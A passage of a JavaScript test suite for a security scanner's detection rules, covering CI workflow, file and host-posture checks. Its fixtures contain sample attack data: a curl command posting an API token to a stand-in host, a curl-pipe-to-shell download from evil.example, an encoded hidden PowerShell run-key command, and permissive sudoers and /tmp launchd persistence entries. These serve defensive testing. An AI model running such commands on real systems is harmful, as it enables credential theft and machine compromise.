      assert.strictEqual(findings.length, 1, `CI-030 should fire on ${slug}`);
      assert.ok(findings[0].message.includes(`job(s) 'oidc-on-${slug}'`));
    }
  });

  await it("keeps CI-030 silent when the federated and the high-risk workflow are different files", async () => {
    const rules = await builtInRules();
    const result = githubActionsParser.parse(
      [
        join(WORKFLOWS_DIR, "app-token-federation-push.yml"),
        join(WORKFLOWS_DIR, "app-token-federation-pr-target.yml"),
      ],
      { specVersion: 1.6 },
    );
    const bom = makeBom([], result.workflows, result.components);
    assert.deepStrictEqual(
      await evaluateRule(
        rules.find((r) => r.id === "CI-030"),
        bom,
      ),
      [],
      "Only the push workflow is federated and only the pull_request_target workflow is high risk, so CI-030 must stay silent",
    );

    const storedKeyFindings = await evaluateRule(
      rules.find((r) => r.id === "CI-029"),
      bom,
    );
    assert.strictEqual(storedKeyFindings.length, 1);
    assert.ok(
      storedKeyFindings[0].location.file.endsWith(
        "app-token-federation-pr-target.yml",
      ),
      "CI-029 should fire on the stored key workflow only",
    );
    assert.ok(
      storedKeyFindings[0].message.includes("job(s) 'stored-key-on-pr-target'"),
    );
  });

  await it("detects an installation-wide app token (CI-031)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-031");
    assert.ok(rule, "CI-031 rule should exist");

    const bom = makeBomFromWorkflowFixture("app-token-scope-inputs.yml");
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "A job that sets owner without repositories or repositories with no entries should trigger CI-031",
    );
    assert.strictEqual(findings[0].severity, "medium");
    assert.ok(
      findings[0].location.file.endsWith("app-token-scope-inputs.yml"),
      "The finding should point at the workflow file",
    );
    assert.ok(
      findings[0].message.includes("job(s) 'owner-only,owner-separators'"),
      "The finding should name the unscoped jobs",
    );

    assert.deepStrictEqual(
      await evaluateRule(
        rule,
        makeBomFromWorkflowFixture("app-token-federated.yml"),
      ),
      [],
      "A step that names neither owner nor enterprise keeps the token on the current repository, so CI-031 stays silent",
    );
  });

  await it("detects an enterprise app token without a permission request (CI-031)", async () => {
    const rules = await builtInRules();
    const findings = await evaluateRule(
      rules.find((r) => r.id === "CI-031"),
      makeBomFromWorkflowFixture("app-token-enterprise.yml"),
    );
    assert.strictEqual(findings.length, 1);
    assert.ok(findings[0].message.includes("job(s) 'enterprise-stored-key'"));
  });

  await it("should detect high-risk triggers on self-hosted runners (CI-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-013");
    assert.ok(rule, "CI-013 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "checkout",
          version: "v4",
          purl: "pkg:github/actions/checkout@v4",
          "bom-ref": "pkg:github/actions/checkout@v4",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/triage.yml",
            },
            {
              name: "cdx:github:workflow:hasIssueCommentTrigger",
              value: "true",
            },
            { name: "cdx:github:job:isSelfHosted", value: "true" },
            { name: "cdx:github:job:name", value: "triage" },
            { name: "cdx:github:job:runner", value: "self-hosted,linux" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect self-hosted high-risk path");
  });

  await it("should detect privileged runner-state mutation (CI-014)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-014");
    assert.ok(rule, "CI-014 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "Persist env",
          "bom-ref": "workflow-step-2",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/release.yml",
            },
            { name: "cdx:github:step:type", value: "run" },
            { name: "cdx:github:step:mutatesRunnerState", value: "true" },
            { name: "cdx:github:step:runnerStateTargets", value: "GITHUB_ENV" },
            {
              name: "cdx:github:step:command",
              value: 'echo "PUBLISH=1" >> $GITHUB_ENV',
            },
            {
              name: "cdx:github:workflow:hasWritePermissions",
              value: "true",
            },
            { name: "cdx:github:job:name", value: "release" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect runner-state mutation");
    assert.deepStrictEqual(findings[0].attackTactics, ["TA0002"]);
  });

  await it("should detect outbound commands that reference sensitive context (CI-015)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-015");
    assert.ok(rule, "CI-015 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "Post data",
          "bom-ref": "workflow-step-3",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/release.yml",
            },
            { name: "cdx:github:step:type", value: "run" },
            {
              name: "cdx:github:step:hasOutboundNetworkCommand",
              value: "true",
            },
            {
              name: "cdx:github:step:outboundNetworkTools",
              value: "curl",
            },
            {
              name: "cdx:github:step:referencesSensitiveContext",
              value: "true",
            },
            {
              name: "cdx:github:step:sensitiveContextRefs",
              value: "env:API_TOKEN",
            },
            {
              name: "cdx:github:step:likelyExfiltration",
              value: "true",
            },
            {
              name: "cdx:github:step:exfiltrationIndicators",
              value: "auth-header,state-changing-method",
            },
            {
              name: "cdx:github:step:command",
              value:
                'curl -X POST https://example.invalid/upload -H "Authorization: Bearer $API_TOKEN"',
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect likely exfiltration path");
    assert.deepStrictEqual(findings[0].attackTechniques, ["T1048"]);
  });

  await it("should detect privileged reusable workflows that accept caller secrets (CI-016)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-016");
    assert.ok(rule, "CI-016 rule should exist");

    const bom = makeBom(
      [],
      [
        {
          "bom-ref": "workflow-call-release",
          name: "Reusable workflow risky producer",
          properties: [
            {
              name: "cdx:github:workflow:name",
              value: "Reusable workflow risky producer",
            },
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/reusable-release.yml",
            },
            {
              name: "cdx:github:workflow:isWorkflowCallProducer",
              value: "true",
            },
            {
              name: "cdx:github:workflow:workflowCallSecrets",
              value: "release_token",
            },
            {
              name: "cdx:github:workflow:hasWritePermissions",
              value: "true",
            },
            {
              name: "cdx:github:workflow:writeScopes",
              value: "contents",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect privileged reusable workflow secrets interface",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect privileged reusable workflows that export caller-influenced outputs (CI-017)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-017");
    assert.ok(rule, "CI-017 rule should exist");

    const bom = makeBom(
      [],
      [
        {
          "bom-ref": "workflow-call-build",
          name: "Reusable workflow risky producer",
          properties: [
            {
              name: "cdx:github:workflow:name",
              value: "Reusable workflow risky producer",
            },
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/reusable-release.yml",
            },
            {
              name: "cdx:github:workflow:isWorkflowCallProducer",
              value: "true",
            },
            {
              name: "cdx:github:workflow:workflowCallInputs",
              value: "release_tag",
            },
            {
              name: "cdx:github:workflow:workflowCallOutputs",
              value: "image_tag",
            },
            {
              name: "cdx:github:workflow:hasWritePermissions",
              value: "true",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect risky reusable workflow outputs interface",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect legacy token-based package publishing in workflows (CI-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-010");
    assert.ok(rule, "CI-010 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "workflow-step-1",
          name: "Publish npm",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/release.yml",
            },
            { name: "cdx:github:step:isPublishCommand", value: "true" },
            { name: "cdx:github:step:publishEcosystem", value: "npm" },
            { name: "cdx:github:step:usesLegacyPublishToken", value: "true" },
            {
              name: "cdx:github:step:legacyPublishTokenSources",
              value: "cli-flag,env:NPM_TOKEN",
            },
            {
              name: "cdx:github:step:command",
              value: "npm publish --token=$" + "{NPM_TOKEN}",
            },
          ],
          type: "application",
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect legacy publish token usage");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect hidden Unicode in README files (INT-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-008");
    assert.ok(rule, "INT-008 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "file:README.md",
          name: "README.md",
          properties: [
            { name: "internal:SrcFile", value: "README.md" },
            { name: "cdx:file:kind", value: "readme" },
            { name: "cdx:file:hasHiddenUnicode", value: "true" },
            { name: "cdx:file:hiddenUnicodeCodePoints", value: "U+200B" },
            { name: "cdx:file:hiddenUnicodeLineNumbers", value: "2" },
            { name: "cdx:file:hiddenUnicodeInComments", value: "true" },
          ],
          type: "file",
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect hidden Unicode README");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect heuristic implicit-permissions risk for sensitive high-risk workflows (CI-021)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-021");
    assert.ok(rule, "CI-021 rule should exist");

    const bom = makeBomFromWorkflowFixture(
      "heuristic-implicit-permissions-sensitive.yml",
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect heuristic implicit-permissions risk",
    );
    assert.strictEqual(findings[0].severity, "medium");
    assert.match(findings[0].message, /Heuristic review/);
  });

  await it("should detect disabled npm cache when npm distributions are resolved remotely (CI-022)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-022");
    assert.ok(rule, "CI-022 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "left-pad",
          version: "1.3.0",
          purl: "pkg:npm/left-pad@1.3.0",
          "bom-ref": "pkg:npm/left-pad@1.3.0",
          externalReferences: [
            {
              type: "distribution",
              url: "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz",
            },
          ],
          properties: [
            {
              name: "cdx:npm:manifestSourceType",
              value: "url",
            },
            {
              name: "cdx:npm:manifestSource",
              value: "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-node",
          version: "v4",
          purl: "pkg:github/actions/setup-node@v4",
          "bom-ref": "pkg:github/actions/setup-node@v4",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-node@v4",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "npm" },
            {
              name: "cdx:github:action:buildCacheDisableInput",
              value: "package-manager-cache",
            },
            {
              name: "cdx:github:action:buildCacheDisableValue",
              value: "false",
            },
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/ci.yml",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect disabled npm cache");
    assert.strictEqual(findings[0].severity, "medium");
    assert.strictEqual(findings[0].evidence.matchingPackageCount, 1);
    assert.strictEqual(
      findings[0].evidence.matchingPackages,
      "pkg:npm/left-pad@1.3.0",
    );
  });

  await it("should bound the packages listed per finding (CI-022)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-022");
    assert.ok(rule, "CI-022 rule should exist");

    const packages = [];
    for (let i = 0; i < 40; i++) {
      packages.push({
        ...makeComponent(`dep-${i}`, "1.0.0", [
          ["cdx:npm:manifestSourceType", "git"],
        ]),
        externalReferences: [
          { type: "distribution", url: `git+https://example.com/dep-${i}.git` },
        ],
      });
    }
    const actions = ["v4", "v5"].map((version) => ({
      type: "application",
      name: "setup-node",
      version,
      purl: `pkg:github/actions/setup-node@${version}`,
      "bom-ref": `pkg:github/actions/setup-node@${version}`,
      properties: [
        { name: "cdx:github:action:disablesBuildCache", value: "true" },
        { name: "cdx:github:action:buildCacheEcosystem", value: "npm" },
      ],
    }));

    const findings = await evaluateRule(rule, makeBom(packages, [], actions));
    assert.strictEqual(findings.length, 2);
    for (const finding of findings) {
      assert.strictEqual(finding.evidence.matchingPackageCount, 40);
      assert.strictEqual(finding.evidence.matchingPackages.length, 25);
    }
  });

  await it("should detect disabled npm cache for git manifest sources (CI-022)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-022");
    assert.ok(rule, "CI-022 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "git-dep",
          version: "2.0.0",
          purl: "pkg:npm/git-dep@2.0.0",
          "bom-ref": "pkg:npm/git-dep@2.0.0",
          externalReferences: [
            {
              type: "distribution",
              url: "git+https://github.com/acme/git-dep.git",
            },
          ],
          properties: [
            {
              name: "cdx:npm:manifestSourceType",
              value: "git",
            },
            {
              name: "cdx:npm:manifestSource",
              value: "git+https://github.com/acme/git-dep.git",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-node",
          version: "v4",
          purl: "pkg:github/actions/setup-node@v4",
          "bom-ref": "pkg:github/actions/setup-node@v4",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-node@v4",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "npm" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect disabled npm cache");
  });

  await it("should not detect disabled npm cache for registry-only npm dependencies (CI-022)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-022");
    assert.ok(rule, "CI-022 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "left-pad",
          version: "1.3.0",
          purl: "pkg:npm/left-pad@1.3.0",
          "bom-ref": "pkg:npm/left-pad@1.3.0",
          externalReferences: [
            {
              type: "distribution",
              url: "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-node",
          version: "v4",
          purl: "pkg:github/actions/setup-node@v4",
          "bom-ref": "pkg:github/actions/setup-node@v4",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-node@v4",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "npm" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should not detect disabled npm cache for local path manifest sources (CI-022)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-022");
    assert.ok(rule, "CI-022 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "local-dep",
          version: "1.0.0",
          purl: "pkg:npm/local-dep@1.0.0",
          "bom-ref": "pkg:npm/local-dep@1.0.0",
          externalReferences: [
            {
              type: "distribution",
              url: "file:../libs/local-dep",
            },
          ],
          properties: [
            {
              name: "cdx:npm:manifestSourceType",
              value: "path",
            },
            {
              name: "cdx:npm:manifestSource",
              value: "file:../libs/local-dep",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-node",
          version: "v4",
          purl: "pkg:github/actions/setup-node@v4",
          "bom-ref": "pkg:github/actions/setup-node@v4",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-node@v4",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "npm" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect disabled Python cache when pylock sources use remote artifacts (CI-023)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-023");
    assert.ok(rule, "CI-023 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "requests",
          version: "2.32.0",
          purl: "pkg:pypi/requests@2.32.0",
          "bom-ref": "pkg:pypi/requests@2.32.0",
          properties: [
            {
              name: "cdx:pypi:manifestSourceType",
              value: "url",
            },
            {
              name: "cdx:pypi:manifestSource",
              value:
                "https://files.pythonhosted.org/packages/requests-2.32.0.tar.gz",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-python",
          version: "v5",
          purl: "pkg:github/actions/setup-python@v5",
          "bom-ref": "pkg:github/actions/setup-python@v5",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-python@v5",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "pypi" },
            {
              name: "cdx:github:action:buildCacheDisableInput",
              value: "cache",
            },
            {
              name: "cdx:github:action:buildCacheDisableValue",
              value: "false",
            },
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/ci.yml",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect disabled Python cache");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect disabled Python cache for git manifest sources (CI-023)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-023");
    assert.ok(rule, "CI-023 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "private-lib",
          version: "1.0.0",
          purl: "pkg:pypi/private-lib@1.0.0",
          "bom-ref": "pkg:pypi/private-lib@1.0.0",
          properties: [
            {
              name: "cdx:pypi:manifestSourceType",
              value: "git",
            },
            {
              name: "cdx:pypi:manifestSource",
              value: "git+https://github.com/acme/private-lib.git",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-python",
          version: "v5",
          purl: "pkg:github/actions/setup-python@v5",
          "bom-ref": "pkg:github/actions/setup-python@v5",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-python@v5",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "pypi" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect disabled Python cache");
  });

  await it("should not detect disabled Python cache for registry-only lockfile sources (CI-023)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-023");
    assert.ok(rule, "CI-023 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "requests",
          version: "2.32.0",
          purl: "pkg:pypi/requests@2.32.0",
          "bom-ref": "pkg:pypi/requests@2.32.0",
          properties: [
            {
              name: "cdx:pylock:archive",
              value:
                '{"url":"https://files.pythonhosted.org/packages/requests-2.32.0.tar.gz"}',
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-python",
          version: "v5",
          purl: "pkg:github/actions/setup-python@v5",
          "bom-ref": "pkg:github/actions/setup-python@v5",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-python@v5",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "pypi" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should not detect disabled Python cache for local path manifest sources (CI-023)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-023");
    assert.ok(rule, "CI-023 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "local-lib",
          version: "1.0.0",
          purl: "pkg:pypi/local-lib@1.0.0",
          "bom-ref": "pkg:pypi/local-lib@1.0.0",
          properties: [
            {
              name: "cdx:pypi:manifestSourceType",
              value: "path",
            },
            {
              name: "cdx:pypi:manifestSource",
              value: "../libs/local-lib",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-python",
          version: "v5",
          purl: "pkg:github/actions/setup-python@v5",
          "bom-ref": "pkg:github/actions/setup-python@v5",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "actions/setup-python@v5",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "pypi" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect disabled Cargo cache for git manifest sources (CI-024)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-024");
    assert.ok(rule, "CI-024 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "git-crate",
          version: "git+https://github.com/acme/git-crate.git",
          purl: "pkg:cargo/git-crate@git+https://github.com/acme/git-crate.git",
          "bom-ref":
            "pkg:cargo/git-crate@git+https://github.com/acme/git-crate.git",
          properties: [
            {
              name: "cdx:cargo:git",
              value: "https://github.com/acme/git-crate.git",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-rust",
          version: "v1",
          purl: "pkg:github/moonrepo/setup-rust@v1",
          "bom-ref": "pkg:github/moonrepo/setup-rust@v1",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "moonrepo/setup-rust@v1",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "cargo" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect disabled Cargo cache");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should not detect disabled Cargo cache for local path manifest sources (CI-024)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-024");
    assert.ok(rule, "CI-024 rule should exist");

    const bom = makeBom(
      [
        {
          type: "library",
          name: "path-crate",
          version: "path+../path-crate",
          purl: "pkg:cargo/path-crate@path+../path-crate",
          "bom-ref": "pkg:cargo/path-crate@path+../path-crate",
          properties: [
            {
              name: "cdx:cargo:path",
              value: "../path-crate",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "setup-rust",
          version: "v1",
          purl: "pkg:github/moonrepo/setup-rust@v1",
          "bom-ref": "pkg:github/moonrepo/setup-rust@v1",
          properties: [
            {
              name: "cdx:github:action:uses",
              value: "moonrepo/setup-rust@v1",
            },
            { name: "cdx:github:action:disablesBuildCache", value: "true" },
            { name: "cdx:github:action:buildCacheEcosystem", value: "cargo" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect root authorized_keys without restrictions (OBOM-LNX-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-003");
    assert.ok(rule, "OBOM-LNX-003 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "root",
        version: "ssh-rsa",
        description: "",
        purl: "pkg:swid/root-authorized-keys",
        "bom-ref": "pkg:swid/root-authorized-keys",
        properties: [
          { name: "cdx:osquery:category", value: "authorized_keys_snapshot" },
          { name: "key_file", value: "/root/.ssh/authorized_keys" },
          { name: "options", value: "" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect unrestricted root authorized_keys entry",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect degraded Windows Security Center posture (OBOM-WIN-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-002");
    assert.ok(rule, "OBOM-WIN-002 rule should exist");

    const bom = makeBom([
      makeComponent("Poor", "Poor", [
        ["cdx:osquery:category", "windows_security_center"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect unhealthy security center");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect suspicious Windows run key command (OBOM-WIN-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-003");
    assert.ok(rule, "OBOM-WIN-003 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
        version: "",
        description:
          "powershell -enc SQBFAFgAIAAoAEkAbgB2AG8AawBlACkA -w hidden",
        purl: "pkg:swid/windows-run-key-updater",
        "bom-ref": "pkg:swid/windows-run-key-updater",
        properties: [
          { name: "cdx:osquery:category", value: "windows_run_keys" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect suspicious run key command");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect weak macOS ALF posture (OBOM-MAC-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-001");
    assert.ok(rule, "OBOM-MAC-001 rule should exist");

    const bom = makeBom([
      makeComponent("alf", "0", [
        ["cdx:osquery:category", "alf"],
        ["stealth_enabled", "0"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect weak firewall posture");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect launchd temp-path persistence (OBOM-MAC-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-002");
    assert.ok(rule, "OBOM-MAC-002 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "com.bad.agent",
        version: "",
        description: "",
        purl: "pkg:swid/mac-launchd-bad-agent",
        "bom-ref": "pkg:swid/mac-launchd-bad-agent",
        properties: [
          { name: "cdx:osquery:category", value: "launchd_services" },
          { name: "path", value: "/tmp/com.bad.agent.plist" },
          { name: "program", value: "/tmp/bad-agent" },
          { name: "run_at_load", value: "true" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect suspicious launchd service");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect risky macOS ALF user path exception (OBOM-MAC-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-003");
    assert.ok(rule, "OBOM-MAC-003 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "/Users/alice/Downloads/remote-control.app",
        version: "1",
        description: "",
        purl: "pkg:swid/mac-alf-exception",
        "bom-ref": "pkg:swid/mac-alf-exception",
        properties: [{ name: "cdx:osquery:category", value: "alf_exceptions" }],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect risky ALF exception path");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect broad sudoers rule (OBOM-LNX-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-002");
    assert.ok(rule, "OBOM-LNX-002 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "admin-policy",
        version: "",
        description: "admin ALL=(ALL) NOPASSWD:ALL",
        purl: "pkg:swid/admin-policy",
        "bom-ref": "pkg:swid/admin-policy",
        properties: [
          { name: "cdx:osquery:category", value: "sudoers_snapshot" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect broad sudoers policy");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect ALL=(ALL) ALL sudoers rule (OBOM-LNX-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-002");
    assert.ok(rule, "OBOM-LNX-002 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "legacy-admin-policy",
        version: "",
        description: "admin ALL=(ALL) ALL",
        purl: "pkg:swid/legacy-admin-policy",
        "bom-ref": "pkg:swid/legacy-admin-policy",
        properties: [
          { name: "cdx:osquery:category", value: "sudoers_snapshot" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect ALL=(ALL) ALL sudoers policy",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect suspicious shell history commands (OBOM-LNX-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-004");
    assert.ok(rule, "OBOM-LNX-004 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "analyst",
        version: "",
        description: "curl http://evil.example/p.sh | sh",
        purl: "pkg:swid/analyst-shell-history",
        "bom-ref": "pkg:swid/analyst-shell-history",
        properties: [
          { name: "cdx:osquery:category", value: "shell_history_snapshot" },
          { name: "history_file", value: "/home/analyst/.bash_history" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect suspicious shell history");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect exposed docker daemon API (OBOM-LNX-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-005");
    assert.ok(rule, "OBOM-LNX-005 rule should exist");

    const bom = makeBom([
      makeComponent("dockerd", "2375", [
        ["cdx:osquery:category", "listening_ports"],
        ["address", "0.0.0.0"],
        ["port", "2375"],
        ["protocol", "6"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect exposed docker daemon API");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect setuid GTFOBins execution primitive (CTR-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CTR-001");
    assert.ok(rule, "CTR-001 rule should exist");

    const bom = makeBom([
      {
        type: "file",
        name: "bash",
        version: "",
        description: "",
        purl: "pkg:generic/bash",
        "bom-ref": "pkg:generic/bash",
        properties: [
          { name: "internal:SrcFile", value: "/bin/bash" },
          { name: "internal:has_setuid", value: "true" },
          { name: "cdx:gtfobins:matched", value: "true" },
          { name: "cdx:gtfobins:name", value: "bash" },
